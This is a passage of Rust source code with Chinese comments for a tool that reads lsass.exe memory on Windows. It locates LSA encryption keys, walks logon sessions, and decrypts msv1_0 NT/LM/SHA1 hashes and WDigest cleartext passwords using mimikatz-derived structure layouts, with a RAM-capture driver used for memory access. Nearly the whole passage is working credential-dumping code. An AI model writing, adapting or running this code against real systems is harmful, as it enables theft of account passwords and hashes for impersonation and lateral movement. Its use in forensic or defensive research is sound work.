        let mut detected: Vec<SessionLayout> = Vec::new();
        for buf in buffers.iter().take(8) {
            for layout in candidate_layouts_from(buf) {
                if !detected.contains(&layout) {
                    detected.push(layout);
                }
            }
        }
        pick(detected)
    })
}

/// 由单个会话缓冲区归纳布局候选：先定 `LogonType`，再按各已知布局共有的相对关系推出其余字段。
/// `Session` 紧跟在 `LogonType` 之后（间隔 8 或 16 字节），`LogonTime`、`LogonServer`、凭据链表依次排在其后。
fn candidate_layouts_from(buf: &[u8]) -> Vec<SessionLayout> {
    (0xB0..0x180)
        .step_by(8)
        .filter(|&logon_type| matches!(read_u32_le(buf, logon_type), Some(0..=0xFF)))
        .flat_map(|logon_type| {
            [0x10usize, 0x08].into_iter().flat_map(move |gap| {
                [0x48usize, 0x38].into_iter().map(move |back| SessionLayout {
                    label: LAYOUT_DETECTED_LABEL,
                    luid: 0x70,
                    user: logon_type - back,
                    domain: logon_type - back + 0x10,
                    logon_type,
                    session: logon_type + gap,
                    logon_time: logon_type + gap + 8,
                    logon_server: logon_type + gap + 0x10,
                    credentials: logon_type + gap + 0x20,
                })
            })
        })
        .filter(|layout| layout.matches(buf))
        .collect()
}

/// 一个登录会话。
#[derive(Debug, Clone)]
pub struct LogonSession {
    pub logon_id: u64,
    pub logon_type: u32,
    pub session_id: u32,
    /// 原始 `FILETIME`。
    pub logon_time: u64,
    pub user: String,
    pub domain: String,
    pub logon_server: String,
    /// msv1_0 等认证包的凭据链表（`KIWI_MSV1_0_CREDENTIALS`）。
    pub credentials_ptr: u64,
    /// 解析出的 msv1_0 凭据。
    pub msv: Vec<MsvCredential>,
}

/// `LogonSessionList` 的定位结果与解析出的会话。
#[derive(Debug, Clone)]
pub struct SessionList {
    pub list_ptr: u64,
    pub count: u32,
    pub signature: &'static str,
    /// 定位所用的模块映像来源（`"disk"` 或 `"memory"`）。
    pub source: &'static str,
    pub layout: SessionLayout,
    /// 通过结构校验的节点数 / 读到的节点总数。
    pub matched: usize,
    pub total: usize,
    pub sessions: Vec<LogonSession>,
}

/// 在候选的 `LogonSessionList` 中选出能通过会话结构校验的那个，并解析出全部会话。
fn read_logon_sessions(read: Reader, base: u64, image: &PeImage, build: u32) -> Result<SessionList, String> {
    let mut empty_list = None;
    for (list_ptr, count_ptr, signature) in logon_list_candidates(base, image) {
        // 桶数是 ULONG，取值不合理时按 1 处理
        let count = read(count_ptr, 4).and_then(|buf| read_u32_le(&buf, 0)).filter(|&count| (1..=64).contains(&count)).unwrap_or(1);
        let mut buffers = Vec::new();
        let mut seen = HashSet::new();
        for index in 0..count {
            let head = list_ptr + (index as u64) * 16;
            let mut current = read_ptr(read, head);
            while let Some(entry) = current {
                if entry == head || !is_user_ptr(entry) || !seen.insert(entry) || buffers.len() >= MAX_LIST_ENTRIES {
                    break;
                }
                let Some(buf) = read(entry, SESSION_READ_SIZE) else { break };
                buffers.push(buf);
                current = read_ptr(read, entry);
            }
        }
        if buffers.is_empty() {
            // 链表头的前后指针都指向自身即为空表
            let head = read(list_ptr, 16).and_then(|head| Some((read_u64_le(&head, 0)?, read_u64_le(&head, 8)?)));
            if empty_list.is_none() && head == Some((list_ptr, list_ptr)) {
                empty_list = Some((list_ptr, signature));
            }
            continue;
        }
        if let Some(layout) = select_session_layout(&buffers, build) {
            let sessions: Vec<_> = buffers.iter().filter(|buf| layout.matches(buf)).filter_map(|buf| parse_session(read, buf, &layout)).collect();
            if !sessions.is_empty() {
                return Ok(SessionList { list_ptr, count, signature, source: "", layout, matched: sessions.len(), total: buffers.len(), sessions });
            }
        }
    }
    match empty_list {
        Some((list_ptr, signature)) => Err(format!("LogonSessionList @ {list_ptr:#x}（特征: {signature}）为空，lsass 中没有任何登录会话")),
        None => Err("LogonSessionList 的候选地址均未通过会话结构校验".to_string()),
    }
}

fn parse_session(read: Reader, buf: &[u8], layout: &SessionLayout) -> Option<LogonSession> {
    let low = |offset| read_u32_le(buf, offset).map(u64::from);
    Some(LogonSession {
        logon_id: low(layout.luid)? | low(layout.luid + 4)? << 32,
        logon_type: read_u32_le(buf, layout.logon_type)?,
        session_id: read_u32_le(buf, layout.session)?,
        logon_time: read_u64_le(buf, layout.logon_time)?,
        user: ustr_at(buf, layout.user)?.read(read, true)?,
        domain: ustr_at(buf, layout.domain)?.read(read, true)?,
        logon_server: ustr_at(buf, layout.logon_server)?.read(read, true)?,
        credentials_ptr: read_u64_le(buf, layout.credentials)?,
        msv: Vec::new(),
    })
}

// ----------------------------------------------------------------
// msv1_0 Primary 凭据
// ----------------------------------------------------------------

/// 解密后的 `MSV1_0_PRIMARY_CREDENTIAL` 各字段偏移（mimikatz 的 x64 布局），`None` 表示该构建没有此字段。
#[derive(Debug, Clone, Copy)]
struct PrimaryCredLayout {
    label: &'static str,
    min_build: u32,
    /// 非 ISO 模式下密文长度恒等于结构体大小，可直接据此判定布局。
    plain_length: usize,
    is_iso: Option<usize>,
    is_nt: usize,
    is_lm: Option<usize>,
    is_sha: Option<usize>,
    nt: usize,
    lm: usize,
    sha: usize,
    /// 24H2+ 上是 DWORD unkD（mimikatz 标注取值 1/2），非 0 即表示受 DPAPI 保护。
    is_dpapi: Option<usize>,
    dpapi: Option<usize>,
}

const PRIMARY_CRED_LAYOUTS: &[PrimaryCredLayout] = &[
    PrimaryCredLayout { label: "24H2+", min_build: 26100, plain_length: 0x7A, is_iso: Some(0x28), is_nt: 0x29, is_lm: Some(0x2A), is_sha: Some(0x2B), nt: 0x46, lm: 0x56, sha: 0x66, is_dpapi: Some(0x2C), dpapi: Some(0x32) },
    PrimaryCredLayout { label: "1607 - 23H2", min_build: 14393, plain_length: 0x7E, is_iso: Some(0x28), is_nt: 0x29, is_lm: Some(0x2A), is_sha: Some(0x2B), nt: 0x4A, lm: 0x5A, sha: 0x6A, is_dpapi: Some(0x2C), dpapi: Some(0x36) },
    PrimaryCredLayout { label: "1511 - 1607", min_build: 10586, plain_length: 0x5C, is_iso: Some(0x20), is_nt: 0x21, is_lm: Some(0x22), is_sha: Some(0x23), nt: 0x28, lm: 0x38, sha: 0x48, is_dpapi: None, dpapi: None },
    PrimaryCredLayout { label: "1507 - 1511", min_build: 10240, plain_length: 0x5A, is_iso: Some(0x20), is_nt: 0x21, is_lm: Some(0x22), is_sha: Some(0x23), nt: 0x26, lm: 0x36, sha: 0x46, is_dpapi: None, dpapi: None },
    PrimaryCredLayout { label: "Vista - 8.1", min_build: 0, plain_length: 0x58, is_iso: None, is_nt: 0x54, is_lm: Some(0x55), is_sha: Some(0x56), nt: 0x20, lm: 0x30, sha: 0x40, is_dpapi: None, dpapi: None },
];

/// 优先按密文长度判定布局（与 build 号无关），长度无法识别（如 ISO 模式）时退回 build 号。
fn select_primary_layout(length: usize, build: u32) -> PrimaryCredLayout {
    PRIMARY_CRED_LAYOUTS
        .iter()
        .copied()
        .find(|layout| layout.plain_length == length)
        .or_else(|| PRIMARY_CRED_LAYOUTS.iter().copied().find(|layout| build >= layout.min_build))
        .unwrap_or(PRIMARY_CRED_LAYOUTS[0])
}

/// 一条 msv1_0 `Primary` 凭据的解析结果。
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct MsvCredential {
    /// 产生该凭据的认证包（`AuthenticationPackageId`）。
    pub package_id: u32,
    /// 判定所用的 `MSV1_0_PRIMARY_CREDENTIAL` 布局。
    pub layout: &'static str,
    pub nt_hash: Option<Vec<u8>>,
    pub lm_hash: Option<Vec<u8>>,
    pub sha1_hash: Option<Vec<u8>>,
    /// DPAPI 保护的 16 字节口令摘要（`isDPAPIProtected` 置位时存在，需另行解密）。
    pub dpapi_blob: Option<Vec<u8>>,
    /// LSA 隔离模式（Credential Guard）加密，密文需安全内核密钥。
    pub iso: bool,
    /// 解密结果未通过结构校验，哈希可能不可信。
    pub unverified: bool,
}

/// 解密结果的结构校验：各 `BOOLEAN` 标志只能取 0/1，两处 `UNICODE_STRING` 头必须自洽。
/// 正确解密必然通过，错误解密（密钥或反馈位宽不对）几乎不可能通过。
fn primary_blob_sane(plain: &[u8], layout: PrimaryCredLayout) -> bool {
    let flag_ok = |offset: usize| matches!(plain.get(offset), Some(0..=1));
    let header_ok = |offset: usize| match (read_u16_le(plain, offset), read_u16_le(plain, offset + 2)) {
        (Some(length), Some(maximum)) => length % 2 == 0 && length <= maximum && maximum as usize <= MAX_USTR_LENGTH,
        _ => false,
    };
    // 24H2+ 的 isDPAPIProtected 位置是 DWORD unkD（mimikatz 标注取值 1/2），非 0 即表示受 DPAPI 保护
    layout.is_iso.is_none_or(flag_ok)
        && flag_ok(layout.is_nt)
        && layout.is_lm.is_none_or(flag_ok)
        && layout.is_sha.is_none_or(flag_ok)
        && layout.is_dpapi.is_none_or(|offset| matches!(plain.get(offset), Some(0..=2)))
        && header_ok(0)
        && header_ok(0x10)
}

/// 遍历会话的 `KIWI_MSV1_0_CREDENTIALS` 链表 `{ next, AuthenticationPackageId, PrimaryCredentials }` 及其下的
/// `KIWI_MSV1_0_PRIMARY_CREDENTIALS` 链表 `{ next, ANSI_STRING Primary, UNICODE_STRING Credentials }`，解密 `Primary` 凭据。
fn msv_credentials(read: Reader, session: &LogonSession, keys: &LsaKeys, build: u32, votes: &mut CfbVotes) -> Vec<MsvCredential> {
    let mut credentials: Vec<MsvCredential> = Vec::new();
    let mut seen = HashSet::new();
    let mut credential_ptr = Some(session.credentials_ptr);
    while let Some(ptr) = credential_ptr {
        if !is_user_ptr(ptr) || !seen.insert(ptr) || seen.len() > MAX_LIST_ENTRIES * 2 {
            break;
        }
        let Some(entry) = read(ptr, 0x18) else { break };
        let package_id = read_u32_le(&entry, 8).unwrap_or(0);
        let mut primary_ptr = read_u64_le(&entry, 0x10);
        while let Some(primary) = primary_ptr {
            if !is_user_ptr(primary) || !seen.insert(primary) || seen.len() > MAX_LIST_ENTRIES * 2 {
                break;
            }
            let Some(entry) = read(primary, 0x28) else { break };
            if ustr_at(&entry, 0x08).and_then(|name| name.read(read, false)).as_deref() == Some("Primary") {
                if let Some(encrypted) = ustr_at(&entry, 0x18) {
                    credentials.extend(decode_primary(read, &encrypted, keys, build, package_id, votes));
                }
            }
            primary_ptr = read_u64_le(&entry, 0).filter(|&next| next != 0);
        }
        credential_ptr = read_u64_le(&entry, 0).filter(|&next| next != 0);
    }
    credentials.dedup_by(|a, b| a.nt_hash == b.nt_hash && a.lm_hash == b.lm_hash && a.sha1_hash == b.sha1_hash);
    credentials
}

/// 解密并解析一条 `Primary` 凭据；没有任何凭据数据时返回 `None`。
fn decode_primary(read: Reader, encrypted: &Ustr, keys: &LsaKeys, build: u32, package_id: u32, votes: &mut CfbVotes) -> Option<MsvCredential> {
    // 密文不是字符串（ISO 模式下长度为头部 + isoSize，不保证为偶数），只校验长度与缓冲区指针
    if encrypted.length == 0 || encrypted.length > encrypted.maximum_length || !is_user_ptr(encrypted.buffer) {
        return None;
    }
    let blob = read(encrypted.buffer, encrypted.length as usize)?;
    if blob.iter().all(|&byte| byte == 0) {
        return None;
    }
    let layout = select_primary_layout(blob.len(), build);
    // 先按当前位宽解密，不通过结构校验再试另一种反馈位宽
    let aes = blob.len() % 8 != 0;
    let mut bits = keys.aes_cfb_bits;
    let mut plain = keys.unprotect(&blob).ok()?;
    let mut sane = primary_blob_sane(&plain, layout);
    if aes && !sane {
        let alternative = if bits == 8 { 128 } else { 8 };
        if let Ok(decrypted) = keys.unprotect_cfb(&blob, alternative) {
            if primary_blob_sane(&decrypted, layout) {
                plain = decrypted;
                sane = true;
                bits = alternative;
            }
        }
    }
    if aes {
        match (sane, bits == 8) {
            (true, true) => votes.bits8 += 1,
            (true, false) => votes.bits128 += 1,
            (false, _) => votes.failed += 1,
        }
    }
    let flag = |offset: usize| plain.get(offset).is_some_and(|&byte| byte != 0);
    let take = |enabled: Option<usize>, offset: usize, length: usize| {
        enabled.filter(|&flag_offset| flag(flag_offset)).and_then(|_| plain.get(offset..offset + length)).map(<[u8]>::to_vec)
    };
    let credential = MsvCredential {
        package_id,
        layout: layout.label,
        nt_hash: take(Some(layout.is_nt), layout.nt, 16),
        lm_hash: take(layout.is_lm, layout.lm, 16),
        sha1_hash: take(layout.is_sha, layout.sha, 20),
        dpapi_blob: layout.dpapi.and_then(|offset| take(layout.is_dpapi, offset, 16)).filter(|blob| blob.iter().any(|&byte| byte != 0)),
        iso: layout.is_iso.is_some_and(flag),
        unverified: !sane,
    };
    (credential.iso || credential.nt_hash.is_some() || credential.lm_hash.is_some() || credential.sha1_hash.is_some() || credential.dpapi_blob.is_some())
        .then_some(credential)
}

// ----------------------------------------------------------------
// WDigest 明文缓存：wdigest!l_LogSessList
// ----------------------------------------------------------------

/// WDigest 条目中口令字段的解析结果。
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WdigestPassword {
    /// 条目只登记了登录会话（用户名/域名），没有缓存口令；WDigest 明文缓存未开启时就是这样。
    NotCached,
    /// 解密出的口令；机器账户的口令是原始字节，以十六进制表示。
    Decrypted(String),
    /// 条目缓存了口令，但读取或解密失败，附带原因。
    Failed(String),
}

/// 一条 WDigest 缓存条目。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WDigestCredential {
    pub user: String,
    pub domain: String,
    pub password: WdigestPassword,
}

/// 在 wdigest 映像中枚举 `l_LogSessList` 的候选地址，返回落在可写数据节内的去重结果：
/// - `mov r64,[rip+X]` 紧跟 `lea r64,[rip+X]`（二者目标相同）的“取首节点 + 取表头”惯用法，覆盖新构建；
/// - `lea rcx,[rip+X]; cmp rbx,rcx|rdx; je`，即 mimikatz 的经典特征。
fn wdigest_list_candidates(base: u64, image: &PeImage) -> Vec<u64> {
    let mut targets: Vec<u64> = Vec::new();
    let mut push = |target: u64| {
        if in_writable_data(base, image, target) && !targets.contains(&target) {
            targets.push(target);
        }
    };
    let ranges = image.exec_ranges();
    for (start, _) in &ranges {
        let code = &image.data[*start..];
        let rip_disp = |at: usize, opcode: u8| -> Option<i32> {
            let (rex, op, modrm) = (code[at], code[at + 1], code[at + 2]);
            (rex & 0x08 != 0 && (0x40..=0x4F).contains(&rex) && op == opcode && modrm & 0xC7 == 0x05)
                .then(|| read_u32_le(code, at + 3))
                .flatten()
                .map(|disp| disp as i32)
        };
        for at in 0..code.len().saturating_sub(14) {
            if let (Some(first), Some(second)) = (rip_disp(at, 0x8B), rip_disp(at + 7, 0x8D)) {
                let target = (start + at + 7) as i64 + first as i64;
                if target >= 0 && target == (start + at + 14) as i64 + second as i64 {
                    push(base + target as u64);
                }
            }
        }
    }
    // 经典形态里的 `je` 既可能是短跳转（74）也可能是近跳转（0f 84）
    for pattern in [&[0x48, 0x3B, 0xD9, 0x74][..], &[0x48, 0x3B, 0xDA, 0x74], &[0x48, 0x3B, 0xD9, 0x0F, 0x84], &[0x48, 0x3B, 0xDA, 0x0F, 0x84]] {
        for position in find_pattern(image, pattern) {
            if let Some(target) = position.checked_sub(7).filter(|&lea| ranges.iter().any(|&(start, end)| start <= lea && lea + 7 <= end))
                .filter(|&lea| image.data[lea..lea + 3] == [0x48, 0x8D, 0x0D])
                .and_then(|lea| rip_reference(base, image, lea, 3))
            {
                push(target);
            }
        }
    }
    targets
}

/// 取出条目中自洽的 `UserName`（非空）、`Domain`、`Password` 三个 `UNICODE_STRING`。
fn wdigest_entry_strings(entry: &[u8]) -> Option<(Ustr, Ustr, Ustr)> {
    match (ustr_at(entry, 0x30), ustr_at(entry, 0x40), ustr_at(entry, 0x50)) {
        (Some(user), Some(domain), Some(password)) if user.is_valid() && !user.is_empty() && domain.is_valid() && password.is_valid() => {
            Some((user, domain, password))
        }
        _ => None,
    }
}

/// 定位 `wdigest!l_LogSessList`：候选须为空表，或首节点的 `Blink` 指回表头且三个字符串字段自洽。
fn wdigest_list_va(read: Reader, base: u64, image: &PeImage) -> Option<u64> {
    wdigest_list_candidates(base, image).into_iter().find_map(|list_va| {
        let head = read(list_va, 16)?;
        match (read_u64_le(&head, 0), read_u64_le(&head, 8)) {
            (Some(flink), Some(blink)) if flink == list_va && blink == list_va => Some(list_va),
            (Some(flink), Some(blink)) if is_user_ptr(flink) && is_user_ptr(blink) => {
                let entry = read(flink, 0x70)?;
                (read_u64_le(&entry, 8) == Some(list_va) && wdigest_entry_strings(&entry).is_some()).then_some(list_va)
            }
            _ => None,
        }
    })
}

/// 遍历 `l_LogSessList` 并解出各条目。条目布局：`+0x20 LUID`、`+0x30 UserName`、`+0x40 Domain`、`+0x50 Password`；
/// 口令以 `Password.MaximumLength` 为长度经 `LsaProtectMemory` 加密，机器账户（`$` 结尾）的口令是原始字节而非 UTF-16。
fn wdigest_credentials(read: Reader, list_va: u64, keys: &LsaKeys) -> Vec<WDigestCredential> {
    let mut credentials: Vec<WDigestCredential> = Vec::new();
    let mut seen = HashSet::new();
    let mut current = read_ptr(read, list_va).filter(|&first| first != list_va);
    while let Some(entry_va) = current {
        if !is_user_ptr(entry_va) || !seen.insert(entry_va) || seen.len() > MAX_LIST_ENTRIES {
            break;
        }
        let Some(entry) = read(entry_va, 0x70) else { break };
        if let Some((user, domain, password)) = wdigest_entry_strings(&entry) {
            if let (Some(user), Some(domain)) = (user.read(read, true), domain.read(read, true)) {
                let machine_account = user.ends_with('$');
                let credential = WDigestCredential { user, domain, password: wdigest_password(read, &password, keys, machine_account) };
                if !credentials.contains(&credential) {
                    credentials.push(credential);
                }
            }
        }
        current = read_u64_le(&entry, 0).filter(|&next| next != 0 && next != list_va);
    }
    credentials
}

fn wdigest_password(read: Reader, password: &Ustr, keys: &LsaKeys, machine_account: bool) -> WdigestPassword {
    // 调用方已校验 length <= maximum_length，所以 length 为 0 就表示条目里没有口令
    if password.length == 0 {
        return WdigestPassword::NotCached;
    }
    if !is_user_ptr(password.buffer) {
        return WdigestPassword::Failed(format!("Password.Buffer={:#x} 不是用户态指针", password.buffer));
    }
    let encrypted = match read(password.buffer, password.maximum_length as usize) {
        Some(encrypted) => encrypted,
        None => return WdigestPassword::Failed(format!("读取 {:#x} 处 {:#x} 字节的口令缓冲区失败", password.buffer, password.maximum_length)),
    };
    let plain = match keys.unprotect(&encrypted) {
        Ok(plain) => plain,
        Err(error) => return WdigestPassword::Failed(error),
    };
    let used = &plain[..plain.len().min(password.length as usize)];
    WdigestPassword::Decrypted(if machine_account { hex(used) } else { utf16_to_string(used) })
}

// ----------------------------------------------------------------
// LsaUnprotectMemory：3DES-CBC / AES-CFB（CNG 实现）
// ----------------------------------------------------------------

#[link(name = "bcrypt")]
unsafe extern "system" {
    fn BCryptOpenAlgorithmProvider(algorithm: *mut *mut c_void, alg_id: *const u16, implementation: *const u16, flags: u32) -> i32;
    fn BCryptCloseAlgorithmProvider(algorithm: *mut c_void, flags: u32) -> i32;
    fn BCryptSetProperty(handle: *mut c_void, property: *const u16, input: *mut u8, input_len: u32, flags: u32) -> i32;
    fn BCryptGenerateSymmetricKey(algorithm: *mut c_void, key: *mut *mut c_void, key_object: *mut u8, key_object_len: u32, secret: *const u8, secret_len: u32, flags: u32) -> i32;
    fn BCryptDestroyKey(key: *mut c_void) -> i32;
    fn BCryptDecrypt(key: *mut c_void, input: *const u8, input_len: u32, padding_info: *mut c_void, iv: *mut u8, iv_len: u32, output: *mut u8, output_len: u32, result_len: *mut u32, flags: u32) -> i32;
    fn BCryptEncrypt(key: *mut c_void, input: *const u8, input_len: u32, padding_info: *mut c_void, iv: *mut u8, iv_len: u32, output: *mut u8, output_len: u32, result_len: *mut u32, flags: u32) -> i32;
}

fn wide(text: &str) -> Vec<u16> {
    text.encode_utf16().chain(once(0)).collect()
}

fn cng_check(status: i32, what: &str) -> Result<(), String> {
    if status >= 0 {
        Ok(())
    } else {
        Err(format!("{what} 失败 (NTSTATUS: {:#010x})", status as u32))
    }
}

/// CNG 对称密钥句柄的 RAII 封装。
struct CngSymKey {
    algorithm: *mut c_void,
    key: *mut c_void,
}

impl CngSymKey {
    /// `algorithm` 取 `"AES"` / `"3DES"`，`chaining` 取 `"ChainingModeECB"` / `"ChainingModeCBC"`。
    /// 密钥对象缓冲区传空，由 CNG 自行分配。
    fn new(algorithm: &str, chaining: &str, secret: &[u8]) -> Result<Self, String> {
        let mut this = Self { algorithm: null_mut(), key: null_mut() };
        let (alg_id, mode, chaining_mode) = (wide(algorithm), wide(chaining), wide("ChainingMode"));
        unsafe {
            cng_check(BCryptOpenAlgorithmProvider(&mut this.algorithm, alg_id.as_ptr(), null(), 0), "BCryptOpenAlgorithmProvider")?;
            cng_check(
                BCryptSetProperty(this.algorithm, chaining_mode.as_ptr(), mode.as_ptr() as *mut u8, (mode.len() * 2) as u32, 0),
                "BCryptSetProperty(ChainingMode)",
            )?;
            cng_check(
                BCryptGenerateSymmetricKey(this.algorithm, &mut this.key, null_mut(), 0, secret.as_ptr(), secret.len() as u32, 0),
                "BCryptGenerateSymmetricKey",
            )?;
        }
        Ok(this)
    }

    /// 以 `iv` 做 CBC 解密；CNG 会就地改写 `iv`，这里传入副本。
    fn decrypt_cbc(&self, iv: &[u8], data: &[u8]) -> Result<Vec<u8>, String> {
        self.crypt(iv, data, false)
    }

    fn encrypt_ecb_block(&self, block: &[u8; 16]) -> Result<[u8; 16], String> {
        let mut output = [0u8; 16];
        let mut produced = 0u32;
        cng_check(
            unsafe { BCryptEncrypt(self.key, block.as_ptr(), 16, null_mut(), null_mut(), 0, output.as_mut_ptr(), 16, &mut produced, 0) },
            "BCryptEncrypt(ECB)",
        )?;
        Ok(output)
    }

    #[cfg(test)]
    fn encrypt_cbc(&self, iv: &[u8], data: &[u8]) -> Result<Vec<u8>, String> {
        self.crypt(iv, data, true)
    }

    /// 无填充的 CBC 加解密，输出与输入等长。
    fn crypt(&self, iv: &[u8], data: &[u8], encrypt: bool) -> Result<Vec<u8>, String> {
        let mut iv_copy = iv.to_vec();
        let mut output = vec![0u8; data.len()];
        let mut produced = 0u32;
        let status = unsafe {
            if encrypt {
                BCryptEncrypt(self.key, data.as_ptr(), data.len() as u32, null_mut(), iv_copy.as_mut_ptr(), iv_copy.len() as u32, output.as_mut_ptr(), output.len() as u32, &mut produced, 0)
            } else {
                BCryptDecrypt(self.key, data.as_ptr(), data.len() as u32, null_mut(), iv_copy.as_mut_ptr(), iv_copy.len() as u32, output.as_mut_ptr(), output.len() as u32, &mut produced, 0)
            }
        };
        cng_check(status, "BCryptDecrypt/Encrypt(CBC)")?;
        output.truncate(produced as usize);
        Ok(output)
    }
}

impl Drop for CngSymKey {
    fn drop(&mut self) {
        unsafe {
            if !self.key.is_null() {
                BCryptDestroyKey(self.key);
            }
            if !self.algorithm.is_null() {
                BCryptCloseAlgorithmProvider(self.algorithm, 0);
            }
        }
    }
}

/// AES-CFB，`segment_bits` 为反馈位宽（128 或 8）。CNG 只提供 ECB 原语，反馈过程手工完成：
/// `out = in ⊕ AES(feedback)`，随后把密文移入移位寄存器。
fn aes_cfb_crypt(key: &[u8], iv: &[u8], data: &[u8], segment_bits: usize, encrypt: bool) -> Result<Vec<u8>, String> {
    let segment = match segment_bits {
        128 => 16,
        8 => 1,
        _ => return Err(format!("不支持的 AES-CFB 反馈位宽: {segment_bits}")),
    };
    if !matches!(key.len(), 16 | 24 | 32) {
        return Err(format!("AES 密钥长度无效: {}", key.len()));
    }
    if iv.len() < 16 {
        return Err("AES-CFB 的 IV 长度不足 16 字节".to_string());
    }
    let cipher = CngSymKey::new("AES", "ChainingModeECB", key)?;
    let mut feedback = [0u8; 16];
    feedback.copy_from_slice(&iv[..16]);
    let mut out = Vec::with_capacity(data.len());
    for block in data.chunks(segment) {
        let keystream = cipher.encrypt_ecb_block(&feedback)?;
        let transformed: Vec<u8> = block.iter().zip(keystream).map(|(&byte, k)| byte ^ k).collect();
        // 移位寄存器移入的始终是密文：加密时为输出，解密时为输入
        let ciphertext: &[u8] = if encrypt { &transformed } else { block };
        feedback.copy_within(block.len()..16, 0);
        feedback[16 - block.len()..].copy_from_slice(ciphertext);
        out.extend_from_slice(&transformed);
    }
    Ok(out)
}

impl LsaKeys {
    /// 等价于 `lsasrv!LsaUnprotectMemory`：密文长度非 8 对齐时走 AES-CFB（反馈位宽取 `aes_cfb_bits`），否则走 3DES-CBC（IV 取前 8 字节）。
    pub fn unprotect(&self, encrypted: &[u8]) -> Result<Vec<u8>, String> {
        self.unprotect_cfb(encrypted, if self.aes_cfb_bits == 8 { 8 } else { 128 })
    }

    fn unprotect_cfb(&self, encrypted: &[u8], cfb_bits: usize) -> Result<Vec<u8>, String> {
        if encrypted.is_empty() {
            return Ok(Vec::new());
        }
        if encrypted.len() % 8 != 0 {
            aes_cfb_crypt(&self.aes_key, &self.iv, encrypted, cfb_bits, false)
        } else if self.des_key.is_empty() || self.iv.len() < 8 || encrypted.is_empty() {
            Err("3DES-CBC 参数无效：需要非空密钥与至少 8 字节的 IV".to_string())
        } else {
            CngSymKey::new("3DES", "ChainingModeCBC", &self.des_key)?.decrypt_cbc(&self.iv[..8], encrypted)
        }
    }
}

// ----------------------------------------------------------------
// 输出
// ----------------------------------------------------------------

/// 登录类型名称（`SECURITY_LOGON_TYPE`），以 `/` 分隔，下标即类型值。
const LOGON_TYPES: &str = "Undefined/Unknown/Interactive/Network/Batch/Service/Proxy/Unlock/NetworkCleartext/NewCredentials/RemoteInteractive/CachedInteractive/CachedRemoteInteractive/CachedUnlock";

/// `lsass` 子命令可选的分析阶段。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum LsassStage {
    All,
    Modules,
    Keys,
    Sessions,
    Msv,
    Wdigest,
}

impl LsassStage {
    pub fn parse(name: Option<&str>) -> Result<Self, String> {
        match name.map(str::trim).map(str::to_ascii_lowercase).as_deref() {
            None | Some("all") | Some("*") => Ok(Self::All),
            Some("modules") | Some("mod") => Ok(Self::Modules),
            Some("keys") | Some("key") => Ok(Self::Keys),
            Some("sessions") | Some("logon") => Ok(Self::Sessions),
            Some("msv") => Ok(Self::Msv),
            Some("wdigest") => Ok(Self::Wdigest),
            Some(other) => Err(format!("未知的 lsass 分析阶段: {other}")),
        }
    }

    fn wants_keys(self) -> bool {
        matches!(self, Self::All | Self::Keys | Self::Msv | Self::Wdigest)
    }

    fn wants_sessions(self) -> bool {
        matches!(self, Self::All | Self::Sessions | Self::Msv)
    }

    fn wants_msv(self) -> bool {
        matches!(self, Self::All | Self::Msv)
    }

    fn wants_wdigest(self) -> bool {
        matches!(self, Self::All | Self::Wdigest)
    }
}

/// lsass 中承载凭据的认证包模块。
const LSASS_CREDENTIAL_MODULES: &[&str] =
    &["lsasrv.dll", "msv1_0.dll", "wdigest.dll", "kerberos.dll", "tspkg.dll", "livessp.dll", "ssp.dll", "cloudAP.dll", "dpapi.dll"];

/// lsass 只读内存分析的结果。
#[derive(Debug, Clone, Default)]
pub struct LsassReport {
    pub pid: u32,
    pub eprocess_va: u64,
    pub directory_table_base: u64,
    pub peb_va: Option<u64>,
    pub build: Option<u32>,
    /// lsass 中与凭据相关的认证包模块。
    pub modules: Vec<ModuleInfo>,
    /// LSA 密钥及其在 lsass 中的位置。
    pub keys: Option<(LsaKeys, LsaKeyLocation)>,
    pub logon_list: Option<SessionList>,
    pub sessions: Vec<LogonSession>,
    pub wdigest: Vec<WDigestCredential>,
    /// msv1_0 凭据对 AES-CFB 反馈位宽的校验计票。
    pub cfb_votes: CfbVotes,
    /// 各阶段的失败与提示，逐条对应输出中的一行 `[!]`。
    pub notes: Vec<String>,
}

/// 分析入口：定位 lsass，依次完成模块枚举、LSA 密钥提取、登录会话遍历、msv1_0 与 WDigest 凭据解析。
/// 各阶段互不中断：某一阶段失败只记入 `notes`，其余阶段照常进行。
pub fn analyze_lsass(stage: LsassStage) -> Result<LsassReport, String> {
    // NtQuerySystemInformation(SystemHandleInformation) 仅在启用 SeDebugPrivilege 后才返回句柄的 Object 指针
    let _ = enable_debug_privilege();
    let context = ProcessMemoryContext::open_by_name("lsass.exe")
        .map_err(|error| format!("{error}；请确认已以管理员身份运行且 MagnetRAMCapture 驱动已加载"))?;
    let read = context.lenient_reader();
    let mut report = LsassReport {
        pid: context.pid(),
        eprocess_va: context.info.eprocess_va as u64,
        directory_table_base: context.info.directory_table_base,
        peb_va: context.peb_address(&read).ok(),
        build: os_build_number(),
        ..Default::default()
    };
    let build = report.build.unwrap_or(0);
    let modules = context.modules(&read)?;
    let pick = |name: &str| modules.iter().find(|module| module.base_name.eq_ignore_ascii_case(name)).cloned();
    report.modules = modules
        .iter()
        .filter(|module| LSASS_CREDENTIAL_MODULES.iter().any(|name| module.base_name.eq_ignore_ascii_case(name)))
        .cloned()
        .collect();
    if stage == LsassStage::Modules {
        return Ok(report);
    }
    let lsasrv = pick("lsasrv.dll").ok_or("lsass 的模块列表中未找到 lsasrv.dll")?;

    // 1. LSA 密钥
    let mut keys = None;
    if stage.wants_keys() {
        match locate(&read, &lsasrv, |image| find_lsa_keys(&read, lsasrv.base, image)) {
            Ok(((found, mut location), source)) => {
                location.source = source;
                keys = Some((found, location));
            }
            Err(error) => report.notes.push(format!("LSA 密钥提取失败：{error}")),
        }
    }

    // 2. 登录会话
    let mut sessions = Vec::new();
    if stage.wants_sessions() {
        match locate(&read, &lsasrv, |image| read_logon_sessions(&read, lsasrv.base, image, build)) {
            Ok((mut list, source)) => {
                list.source = source;
                sessions = std::mem::take(&mut list.sessions);
                report.logon_list = Some(list);
            }
            Err(error) => report.notes.push(error),
        }
    }

    // 3. msv1_0 凭据。AES-CFB 的反馈位宽在这里由全部凭据计票判定，随后用于 WDigest 的解密
    if stage.wants_msv() {
        if keys.is_none() && !sessions.is_empty() {
            report.notes.push("缺少 LSA 密钥，以下会话不解析 msv1_0 凭据".to_string());
        }
        for session in &mut sessions {
